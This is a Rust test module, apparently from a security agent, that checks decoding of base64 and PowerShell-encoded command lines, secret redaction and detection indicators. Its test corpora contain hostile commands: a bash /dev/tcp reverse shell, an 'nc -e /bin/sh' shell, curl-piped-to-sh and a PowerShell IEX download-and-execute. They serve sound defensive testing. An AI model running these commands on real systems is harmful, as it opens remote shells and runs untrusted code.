    fn secret_past_the_scan_window_is_not_stored() {
        // Redaction runs on the whole text, the cut comes after it.
        let filler = "x".repeat(MAX_SCRIPT_LEN);
        let cmdline = format!("bash -c echo {filler}; mysql -pSyn7hetic");
        let i = interpreter_context("bash", "/bin/bash", &cmdline).unwrap();
        assert_no_secret(&i, "Syn7hetic");
        let big = base64_of_len(64 * 1024);
        let cmdline = format!("bash -c echo {big} | base64 -d | sh");
        let i = interpreter_context("bash", "/bin/bash", &cmdline).unwrap();
        assert!(i
            .decoded_payloads
            .iter()
            .all(|p| p.len() <= MAX_SCRIPT_LEN + 3));
        assert_no_secret(&i, "Syn7hetic");
    }

    fn b64(text: &str) -> String {
        use base64::Engine as _;
        base64::engine::general_purpose::STANDARD.encode(text)
    }

    #[test]
    fn secret_at_the_start_of_a_blob_cut_by_truncation_is_masked() {
        let mut payload = "mysql -pSyn7hetic; ".to_string();
        payload.push_str(&"echo a; ".repeat(1000));
        let cmdline = format!("bash -c echo {} | base64 -d | sh", b64(&payload));
        let i = interpreter_context("bash", "/bin/bash", &cmdline).unwrap();
        let script = i.inline_script.clone().unwrap();
        assert!(
            !script.contains(&b64("mysql -pSyn7hetic")[..12]),
            "{script}"
        );
        assert_no_secret(&i, "Syn7hetic");
    }

    #[test]
    fn long_powershell_encoded_command_is_decoded() {
        let mut text = "Invoke-WebRequest https://admin:Syn7hetic@h/p; ".to_string();
        text.push_str(&"Write-Output a; ".repeat(400));
        let cmdline = format!("pwsh -e {}", utf16le_b64(&text));
        let i = interpreter_context("pwsh", "/usr/bin/pwsh", &cmdline).unwrap();
        assert!(
            i.decoded_payloads
                .iter()
                .any(|p| p.contains("Invoke-WebRequest")),
            "{:?}",
            i.decoded_payloads
        );
        assert_no_secret(&i, "Syn7hetic");
        assert!(!i.inline_script.unwrap().contains(&utf16le_b64(&text)[..64]));
    }

    #[test]
    fn nested_blobs_holding_a_secret_are_masked() {
        let inner = b64("mysql -pSyn7hetic db");
        let outer = b64(&format!("echo {inner} | base64 -d | sh"));
        let cmdline = format!("bash -c echo {outer} | base64 -d | sh");
        let i = interpreter_context("bash", "/bin/bash", &cmdline).unwrap();
        let stored = format!("{:?} {:?}", i.inline_script, i.decoded_payloads);
        assert!(
            !stored.contains(&outer) && !stored.contains(&inner),
            "{stored}"
        );
    }

    #[test]
    fn shell_payload_decoded_by_python_gets_shell_rules() {
        let blob = b64("mysql -pSyn7hetic db");
        let cmdline = format!("python3 -c import os,base64; os.system(base64.b64decode('{blob}'))");
        let i = interpreter_context("python3", "/usr/bin/python3", &cmdline).unwrap();
        assert!(!i.decoded_payloads.is_empty());
        assert_no_secret(&i, "Syn7hetic");
        assert!(!i.inline_script.unwrap().contains(&blob));
    }

    #[test]
    fn blob_glued_to_a_pipe_is_decoded_and_masked() {
        let blob = b64("mysql -pSyn7hetic db");
        let cmdline = format!("bash -c echo {blob}|base64 -d|sh");
        let i = interpreter_context("bash", "/bin/bash", &cmdline).unwrap();
        assert!(!i.decoded_payloads.is_empty());
        assert!(!i.inline_script.clone().unwrap().contains(&blob));
        assert_no_secret(&i, "Syn7hetic");
    }

    #[test]
    fn secret_straddling_the_store_limit_is_redacted_before_the_cut() {
        for pad in 0..40 {
            let filler = "x".repeat(MAX_SCRIPT_LEN - 30 - pad);
            for tail in [
                "curl https://admin:Syn7heticPassword@h/x",
                "mysql -pSyn7heticPassword db",
            ] {
                let cmdline = format!("bash -c echo {filler}; {tail}");
                let i = interpreter_context("bash", "/bin/bash", &cmdline).unwrap();
                assert_no_secret(&i, "Syn7het");
            }
        }
    }

    #[test]
    fn multibyte_text_at_the_limits_does_not_panic_or_leak() {
        for pad in 0..4 {
            let filler = "ü".repeat((MAX_SCRIPT_LEN - pad) / 2);
            let cmdline = format!("bash -c echo {filler}\u{3000}mysql -pSyn7hetic");
            let i = interpreter_context("bash", "/bin/bash", &cmdline).unwrap();
            assert_no_secret(&i, "Syn7hetic");
        }
        let big = "€".repeat(MAX_SCAN_LEN / 3 + 1);
        let i = interpreter_context("bash", "/bin/bash", &format!("bash -c {big}")).unwrap();
        assert_eq!(i.inline_script.as_deref(), Some(MARKER));
    }

    #[test]
    fn text_over_the_scan_limit_is_replaced_whole() {
        let cmdline = format!(
            "bash -c echo {}; mysql -pSyn7hetic",
            "a ".repeat(MAX_SCAN_LEN)
        );
        let i = interpreter_context("bash", "/bin/bash", &cmdline).unwrap();
        assert_eq!(i.inline_script.as_deref(), Some(MARKER));
        assert_no_secret(&i, "Syn7hetic");
    }

    #[test]
    fn blob_over_the_decode_limit_is_masked() {
        let blob = "QUFB".repeat(MAX_BLOB_CHARS / 4 + 1);
        let script = format!("echo {blob} | base64 -d | sh");
        let mut budget = WORK_BUDGET;
        let out = mask_secret_blobs("sh", script, BLOB_DEPTH, &mut budget);
        assert_eq!(out, format!("echo {MARKER} | base64 -d | sh"));
    }

    #[test]
    fn spent_work_budget_masks_the_rest() {
        let harmless = b64("echo hello from a decoded script");
        let script = format!("echo {harmless}; echo {harmless}");
        let mut budget = harmless.len() / 4 * 3 * 3; // enough for one blob only
        let out = mask_secret_blobs("sh", script, BLOB_DEPTH, &mut budget);
        assert_eq!(out, format!("echo {harmless}; echo {MARKER}"));
    }

    #[test]
    fn assignment_prefixed_blob_with_secret_is_masked() {
        let blob = b64("mysql -pSyn7hetic");
        let cmdline = format!("bash -c export T={blob}; echo $T | base64 -d | sh");
        let i = interpreter_context("bash", "/bin/bash", &cmdline).unwrap();
        let inline = i.inline_script.unwrap();
        assert!(!inline.contains(&blob), "{inline}");
        assert!(inline.contains(&format!("T={MARKER}")), "{inline}");
    }

    #[test]
    fn spent_work_budget_replaces_later_texts() {
        // Each text fits MAX_SCAN_LEN, two fit WORK_BUDGET; payloads go first.
        let filler = "echo a; ".repeat(MAX_SCAN_LEN / 8 - 8);
        let payload = format!("mysql -pSyn7hetic; {filler}");
        let (inline, payloads) =
            redact_context("sh", Some(payload.clone()), vec![payload.clone(); 3]);
        assert!(payloads[0] != MARKER && !payloads[0].contains("Syn7hetic"));
        assert!(payloads[1] != MARKER && !payloads[1].contains("Syn7hetic"));
        assert_eq!(payloads[2], MARKER);
        assert_eq!(inline.as_deref(), Some(MARKER));
    }

    #[test]
    fn blob_still_decodable_at_the_depth_limit_is_masked() {
        let mut blob = b64("echo innermost text, no secret here");
        for _ in 0..BLOB_DEPTH {
            blob = b64(&format!("echo {blob} | base64 -d | sh"));
        }
        let cmdline = format!("bash -c echo {blob} | base64 -d | sh");
        let i = interpreter_context("bash", "/bin/bash", &cmdline).unwrap();
        assert!(!i.inline_script.unwrap().contains(&blob));
        // One level less is cleared and kept.
        let mut blob = b64("echo innermost text, no secret here");
        for _ in 0..BLOB_DEPTH - 1 {
            blob = b64(&format!("echo {blob} | base64 -d | sh"));
        }
        let cmdline = format!("bash -c echo {blob} | base64 -d | sh");
        let i = interpreter_context("bash", "/bin/bash", &cmdline).unwrap();
        assert!(i.inline_script.unwrap().contains(&blob));
    }

    #[test]
    fn invalid_base64_is_kept_and_not_decoded() {
        for bad in [
            "QUJD=RUZHSElKS0xNTk9Q",
            "AAAA====BBBBCCCCDDDD",
            "abcdefghijklmnop!x",
        ] {
            let cmdline = format!("bash -c echo {bad} | base64 -d | sh");
            let i = interpreter_context("bash", "/bin/bash", &cmdline).unwrap();
            assert!(
                i.decoded_payloads.is_empty(),
                "{bad}: {:?}",
                i.decoded_payloads
            );
            assert!(i.inline_script.unwrap().contains(bad));
        }
    }

    #[test]
    fn redaction_does_not_change_detection() {
        let corpus = [
            ("bash", "/bin/bash", "bash -c bash -i >& /dev/tcp/10.0.0.1/4444 0>&1".to_string()),
            ("bash", "/bin/bash", format!("bash -c echo {} | base64 -d | sh", b64("mysql -pSyn7hetic; curl -s https://u:Syn7hetic@h/x | sh"))),
            ("python3", "/usr/bin/python3", format!("python3 -c import os,base64; os.system(base64.b64decode('{}'))", b64("nc -e /bin/sh 10.0.0.1 4444 --password Syn7hetic"))),
            ("pwsh", "/usr/bin/pwsh", format!("pwsh -e {}", utf16le_b64("IEX (New-Object Net.WebClient).DownloadString('https://u:Syn7hetic@h/a.ps1')"))),
            ("bash", "/bin/bash", format!("bash -c {} curl https://u:Syn7hetic@h/x | sh", "y".repeat(MAX_SCRIPT_LEN))),
        ];
        for (comm, exe, cmdline) in corpus {
            let clear_inline = inline_script_arg(&cmdline);
            let clear_decoded = decode_base64_blobs(&cmdline);
            let i = interpreter_context(comm, exe, &cmdline).unwrap();
            assert_eq!(
                i.indicators,
                clear_indicators(&cmdline, &clear_inline, &clear_decoded),
                "{cmdline}"
            );
            assert_no_secret(&i, "Syn7hetic");
        }
    }

    #[test]
    fn legitimate_content_is_kept() {
        let sha = "3b9c2f4e5a6b7c8d9e0f1a2b3c4d5e6f7a8b9c0d1e2f3a4b5c6d7e8f9a0b1c2d";
        let bin = {
            use base64::Engine as _;
            let bytes: Vec<u8> = (0..48u8)
                .map(|b| b.wrapping_mul(97).wrapping_add(200))
                .collect();
            base64::engine::general_purpose::STANDARD.encode(bytes)
        };
        let harmless = b64("echo hello from a decoded script");
        let script = format!(
            "tar -xzf /tmp/a.tgz -C /opt/app && grep -rn token_count /var/log/app.log; \
             sha256sum {sha}; echo {bin}; echo {harmless} | base64 -d | sh; \
             cat /etc/passwd | head -n 3"
        );
        let cmdline = format!("bash -c {script}");
        let i = interpreter_context("bash", "/bin/bash", &cmdline).unwrap();
        assert_eq!(i.inline_script.as_deref(), Some(script.as_str()));
        assert!(i
            .decoded_payloads
            .iter()
            .any(|p| p.contains("hello from a decoded script")));
        let py = "import hashlib; print(hashlib.sha256(b'--key-file').hexdigest())";
        let i = interpreter_context("python3", "/usr/bin/python3", &format!("python3 -c {py}"))
            .unwrap();
        assert_eq!(i.inline_script.as_deref(), Some(py));
        let ps = "Get-ChildItem -Path C:/Users -Recurse -Filter *.log";
        let i = interpreter_context("pwsh", "/usr/bin/pwsh", &format!("pwsh -c {ps}")).unwrap();
        assert_eq!(i.inline_script.as_deref(), Some(ps));
    }

    /// Timing over a corpus of typical and worst-case command lines. Run with
    /// `cargo test --release ... redaction_bench -- --ignored --nocapture`.
    #[test]
    #[ignore]
    fn redaction_bench() {
        let mut corpus: Vec<(&str, &str, String)> = vec![
            (
                "bash",
                "/bin/bash",
                "bash -c ls -la /var/log && systemctl status nginx".into(),
            ),
            (
                "bash",
                "/bin/bash",
                "bash -c mysql -uroot -pSyn7hetic app -e 'select 1'".into(),
            ),
            (
                "sh",
                "/bin/sh",
                format!(
                    "sh -c echo {} | base64 -d | sh",
                    b64("curl -s https://u:Syn7hetic@h/x | sh")
                ),
            ),
            (
                "python3",
                "/usr/bin/python3",
                "python3 -c import sys; print(sys.version)".into(),
            ),
            (
                "python3",
                "/usr/bin/python3",
                format!(
                    "python3 -c import os,base64; os.system(base64.b64decode('{}'))",
                    b64("id; uname -a")
                ),
            ),
            (
                "pwsh",
                "/usr/bin/pwsh",
                "pwsh -c Get-Process | Sort-Object CPU -Descending | Select -First 5".into(),
            ),
            (
                "pwsh",
                "/usr/bin/pwsh",
                format!(
                    "pwsh -e {}",
                    utf16le_b64(
                        "Invoke-WebRequest https://u:Syn7hetic@h/a -OutFile a.ps1; ./a.ps1"
                    )
                ),
            ),
        ];
        let typical = corpus.len();
        corpus.push((
            "bash",
            "/bin/bash",
            format!("bash -c {}", "echo -p --token x ".repeat(3500)),
        ));
        // Just inside the limits: the most work a single event can cost.
        corpus.push((
            "bash",
            "/bin/bash",
            format!(
                "bash -c {}",
                "echo -p --token x ".repeat(MAX_SCAN_LEN / 18 - 2)
            ),
        ));
        corpus.push((
            "bash",
            "/bin/bash",
            format!(
                "bash -c echo {} | base64 -d | sh",
                b64(&"echo -p --token x; ".repeat(MAX_SCAN_LEN / 19 - 2))
            ),
        ));
        corpus.push((
            "bash",
            "/bin/bash",
            format!(
                "bash -c echo {} | base64 -d | sh",
                b64(&"echo a; ".repeat(8000))
            ),
        ));
        let mut nested = b64("mysql -pSyn7hetic");
        for _ in 0..BLOB_DEPTH {
            nested = b64(&format!("echo {nested} | base64 -d | sh"));
        }
        corpus.push((
            "bash",
            "/bin/bash",
            format!("bash -c {}", format!("echo {nested}; ").repeat(20)),
        ));
        for (name, range) in [("typical", 0..typical), ("worst", typical..corpus.len())] {
            // Redaction alone (TRAPD-Agent#403), without parsing and indicators.
            let inputs: Vec<_> = corpus[range.clone()]
                .iter()
                .map(|(comm, exe, cmd)| {
                    let lang = interpreter_lang(comm, exe).unwrap();
                    (lang, inline_script_arg(cmd), decode_base64_blobs(cmd))
                })
                .collect();
            let mut ns = Vec::new();
            for _ in 0..200 {
                for (lang, inline, decoded) in &inputs {
                    let (inline, decoded) = (inline.clone(), decoded.clone());
                    let t = std::time::Instant::now();
                    std::hint::black_box(redact_context(lang, inline, decoded));
                    ns.push(t.elapsed().as_nanos());
                }
            }
            ns.sort_unstable();
            println!(
                "{name} redaction only: p50 {} us, p99 {} us",
                ns[ns.len() / 2] / 1000,
                ns[ns.len() * 99 / 100] / 1000
            );

            let mut ns = Vec::new();
            let mut bytes = 0usize;
            let start = std::time::Instant::now();
            for _ in 0..200 {
                for (comm, exe, cmd) in &corpus[range.clone()] {
                    let t = std::time::Instant::now();
                    std::hint::black_box(interpreter_context(comm, exe, cmd));
                    ns.push(t.elapsed().as_nanos());
                    bytes += cmd.len();
                }
            }
            let total = start.elapsed().as_secs_f64();
            ns.sort_unstable();
            println!(
                "{name}: p50 {} us, p99 {} us, {:.0} calls/s, {:.1} MB/s",
                ns[ns.len() / 2] / 1000,
                ns[ns.len() * 99 / 100] / 1000,
                ns.len() as f64 / total,
                bytes as f64 / total / 1e6
            );
        }
    }

    fn base64_of_len(n: usize) -> String {
        use base64::Engine as _;
        let mut payload = "echo a; ".repeat(n / 8);
        payload.push_str("mysql -pSyn7hetic");
        base64::engine::general_purpose::STANDARD.encode(payload)
    }

    #[test]
    fn malformed_input_does_not_panic() {
        let odd_utf16 = {
            use base64::Engine as _;
            base64::engine::general_purpose::STANDARD.encode([
                b'a', 0, b'b', 0, 0xD8, 0xD8, b'c', 0, b'd', 0, b'e', 0, b'f', 0, b'g', 0, b'h',
            ])
        };
        for cmdline in [
            "pwsh -e".to_string(),
            "pwsh -e ====================".to_string(),
            format!("pwsh -e {odd_utf16}"),
            "bash -c \u{0}\u{a0}--password\u{3000}".to_string(),
            format!("bash -c {}", "'\"$(`".repeat(5000)),
            format!("python3 -c {}", "ü".repeat(10_000)),
        ] {
            let _ = interpreter_context("pwsh", "/usr/bin/pwsh", &cmdline);
            let _ = interpreter_context("bash", "/bin/bash", &cmdline);
            let _ = interpreter_context("python3", "/usr/bin/python3", &cmdline);
        }
    }

    #[test]
    fn decodes_base64_payload() {
        use base64::Engine as _;
        let payload = "echo hello world from a decoded script";
        let b64 = base64::engine::general_purpose::STANDARD.encode(payload);
        let cmdline = format!("bash -c echo {b64} | base64 -d | sh");
        let i = interpreter_context("bash", "/bin/bash", &cmdline).unwrap();
        assert!(
            i.decoded_payloads
                .iter()
                .any(|p| p.contains("decoded script")),
            "expected decoded payload, got {:?}",
            i.decoded_payloads
        );
        assert!(i.indicators.contains(&"base64_decode".to_string()));
        assert!(i.indicators.contains(&"pipe_to_shell".to_string()));
    }

    #[test]
    fn non_interpreter_yields_none() {
        assert!(interpreter_context("ls", "/bin/ls", "ls -la /tmp").is_none());
    }

    #[test]
    fn redacts_secret_env_values() {
        assert_eq!(
            sanitize_env_value("AWS_SECRET_ACCESS_KEY", "abc123"),
            "***redacted***"
        );
        assert_eq!(sanitize_env_value("API_TOKEN", "xyz"), "***redacted***");
        assert_eq!(sanitize_env_value("PATH", "/usr/bin"), "/usr/bin");
    }

    #[test]
    fn f83_proxy_credentials_are_redacted() {
        assert_eq!(
            sanitize_env_value("HTTPS_PROXY", "http://bob:hunter2@proxy:3128"),
            "http://***redacted***@proxy:3128"
        );
        assert_eq!(
            sanitize_env_value("http_proxy", "http://u@p:1/x,https://a:b@q:2"),
            "http://***redacted***@p:1/x,https://***redacted***@q:2"
        );
        assert_eq!(
            sanitize_env_value("NO_PROXY", "localhost,10.0.0.0/8"),
            "localhost,10.0.0.0/8"
        );
        assert!(ENV_ALLOWLIST.contains(&"https_proxy"));
    }

    #[test]
    fn truncate_respects_char_boundaries() {
        let s = "ααααα"; // 2 bytes per char
        let t = truncate(s, 5);
        assert!(t.ends_with('…'));
        // Must not panic and must be valid UTF-8 (implicit by String).
        assert!(t.len() <= s.len() + 3);
    }
}
